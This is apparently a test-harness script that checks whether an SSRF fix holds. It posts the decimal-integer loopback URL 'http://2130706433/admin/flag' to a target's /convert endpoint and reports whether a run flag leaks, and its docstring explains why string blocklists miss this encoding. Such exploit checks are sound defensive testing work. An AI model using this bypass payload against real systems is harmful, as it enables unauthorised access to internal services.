"""Variant (tag: ssrf): reach the loopback admin asset via a DECIMAL-INTEGER IP encoding.

Distinct bypass family: ``2130706433`` is ``127.0.0.1`` written as a single 32-bit integer.
The C resolver (``inet_aton`` behaviour, via ``getaddrinfo``) parses it back to the loopback
address, so the fetch reaches ``/admin/flag`` and the request arrives from ``127.0.0.1``. A
string blocklist of ``127.0.0.1``/``localhost`` does not recognise the integer form at all.
The reference fix runs its check on the RESOLVED address, so the decimal form is refused like
any other loopback address.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

# 2130706433 == 0x7f000001 == 127.0.0.1 as a single decimal integer.
ssrf_url = "http://2130706433/admin/flag"


def convert(url: str) -> tuple[int, str]:
    body = urllib.parse.urlencode({"url": url}).encode("utf-8")
    req = urllib.request.Request(base + "/convert", data=body, method="POST")
    try:
        resp = urllib.request.urlopen(req, timeout=20)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = convert(ssrf_url)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
